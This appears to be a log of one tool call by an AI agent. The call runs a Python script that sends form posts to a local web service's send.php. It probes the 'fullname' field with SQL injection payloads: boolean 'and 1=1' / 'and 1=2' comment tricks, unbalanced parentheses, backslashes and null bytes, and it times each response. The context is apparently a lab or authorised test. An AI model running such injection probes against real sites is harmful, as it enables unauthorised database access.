# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse, time\n\ndef post(fields):\n    body=urllib.parse.urlencode(fields)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=20)\n    t=time.time()\n    c.request('POST','/send.php',body,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); b=r.read().decode(errors='replace'); c.close()\n    return r.status, ('Contact sent successfully' in b), ('Contact form submitted' in b), round(time.time()-t,3)\n\nbase={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}\n# 真正区分实验：合法 vs 必然 SQL 语法破坏（未闭合括号、无引号破坏）\ntests=[\n ('base', base),\n ('broken-paren', {**base,'fullname':\"test(('(\"}),\n ('broken-backslash', {**base,'fullname':\"test\\\\\\\\\\\\\\\\\"}),\n ('null-byte', {**base,'fullname':'test\\x00'}),\n ('extremely-long', {**base,'fullname':'A'*5000}),\n ('empty', {**base,'fullname':''}),\n ('andfalse', {**base,'fullname':\"test' and 1=2-- \"}),\n ('andtrue', {**base,'fullname':\"test' and 1=1-- \"}),\n]\nfor label,d in tests:\n    print(label, post(d))\nPY"},"identifier":"true_discriminating_tests"}
```

